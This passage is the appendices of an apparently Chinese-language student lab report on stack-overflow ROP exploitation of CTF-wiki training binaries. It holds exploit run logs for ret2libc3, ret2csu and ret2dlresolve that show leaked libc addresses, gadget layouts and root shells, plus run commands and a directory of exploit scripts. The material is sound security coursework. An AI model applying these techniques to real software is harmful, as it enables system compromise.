0xffffece0: 0xffffecfc 0x00000000 0x00000001 0x00000000
```

`ebp - eax = 0x6c`，返回地址偏移 `0x70 = 112`。

## B.2 ret2libc3 的泄露与映射

```text
[*] puts@plt = 0x8048460, _start = 0x80484d0, __libc_start_main@got = 0x804a024
[*] leaked __libc_start_main = 0x40852de0
[*] libc base = 0x40838000
[*] maps: 40838000-40851000 r--p ... /usr/lib/i386-linux-gnu/libc-2.31.so
[*] libc base = 0x40838000, system = 0x40879780, /bin/sh = 0x409c6363
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2libc3
```

## B.3 ret2csu 的三阶段

```text
[*] write@got = 0x601018, read@got = 0x601020, bss = 0x601040
[*] csu front = 0x400600, csu end = 0x40061a
[*] 阶段 1：write(1, write@got, 8) 泄露 libc
[*] leaked write = 0x7fffff6e6280
[*] libc base = 0x7fffff5d8000, execve = 0x7fffff6bb170
[*] 阶段 2：read(0, bss, 16) 写入 execve 地址与 /bin/sh
[*] 阶段 3：execve(bss+8, NULL, NULL)
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2csu
```

## B.4 ret2dlresolve 的布局

```text
[*] bss = 0x804c028, base = 0x804c828
[*] VERSYM[0x464] = 0 -> version=NULL
[*] fake reloc @ 0x804c838, fake sym @ 0x804c84c, "system" @ 0x804c85c
[*] reloc_index = 0x44d4, r_info = 0x46407, st_name = 0x45b0
[*] stage1 = 144 bytes, stage2 = 136 bytes
uid=0(root) gid=0(root) groups=0(root)
PWNED_ret2dlresolve
```

# 附录 C　目录与复现

## C.1 源码目录

```text
宋禹彤_202628015059017_ex2A_src/
├── docker/{Dockerfile,run.sh,requirements.txt}
├── targets/{靶场二进制, 源码, Makefile, README.md, fetch_targets.sh}
├── basic/{ret2text,ret2shellcode,ret2syscall,ret2libc1,ret2libc2,ret2libc3}/exploit.py
├── medium/ret2csu/exploit.py
├── advanced/ret2dlresolve/exploit.py
├── tools/{gdb_qemu.sh,patch_rwx.py,checksec_all.sh,collect_evidence.sh,run_all.py}
├── evidence/{checksec,disasm,gdb,runs,hashes.txt,verify.json}
└── report/{report.md,report.css,build_report.py,figures/}
```

## C.2 常用命令

```bash
# 进入环境
./docker/run.sh

# 单题交互式
cd basic/ret2text && python3 exploit.py

# 单题自动验证
cd basic/ret2text && AUTO=1 python3 exploit.py

# 全部验证
python3 tools/run_all.py

# 采集证据
./tools/collect_evidence.sh

# gdb（qemu gdbstub）
tools/gdb_qemu.sh targets/ret2text 0x80486ae
tools/gdb_qemu.sh targets/level5 0x40057f
```

## C.3 报告构建

报告源文件是 `report/report.md`，插图由 `report/figures/make_figures.py` 生成，构建脚本是 `report/build_report.py`：

```bash
cd report
python3 -m venv .venv-report
. .venv-report/bin/activate
pip install weasyprint python-docx pyyaml
python3 figures/make_figures.py
python3 build_report.py
```

在 macOS 上，WeasyPrint 需要将 Homebrew 的库路径加入 `DYLD_FALLBACK_LIBRARY_PATH`，构建脚本会自动设置。生成的 PDF 与 DOCX 输出至 `EX2A` 目录。

# 附录 D　参考资料

1. 《软件与系统安全》实验 2 讲解，2026，课件第 4–75 页、第 115 页。
2. CTF-wiki，基本 ROP：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/
3. CTF-wiki，中级 ROP：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/
4. CTF-wiki，高级 ROP / ret2dlresolve：https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/advanced-rop/ret2dlresolve/
5. CTF-wiki，ctf-challenges 靶场仓库：https://github.com/ctf-wiki/ctf-challenges
6. Randal E. Bryant, David R. O'Hallaron. *Computer Systems: A Programmer's Perspective*, 3rd ed. 第 3 章（栈帧、调用约定）、第 7 章（链接、PLT/GOT）、第 9 章（虚拟内存）。
7. pwntools 文档：https://docs.pwntools.com/
8. ROPgadget：https://github.com/JonathanSalwan/ROPgadget
9. libc-database：https://github.com/niklasb/libc-database
10. Nightmare ROP：https://guyinatuxedo.github.io/rop.html
11. ired.team，ret2libc：https://www.ired.team/offensive-security/code-injection-process-injection/binary-exploitation/return-to-libc-ret2libc

# 附录 E　提交说明

最终提交的 ZIP 结构：

```text
宋禹彤_202628015059017_EX2A/
├── 宋禹彤_202628015059017_ex2A_src/        # 源码 + Git 历史 + 证据 + 报告源文件
├── 宋禹彤_202628015059017_ex2A_report.pdf
├── 宋禹彤_202628015059017_ex2A_report.docx
└── 宋禹彤_202628015059017_ex2A_play.mp4    # 演示视频
```

压缩包采用无加密 ZIP 格式；`package.sh` 用于校验所需文件完整性、排除构建缓存、执行 `zip -r -X` 打包并计算 SHA-256 摘要。
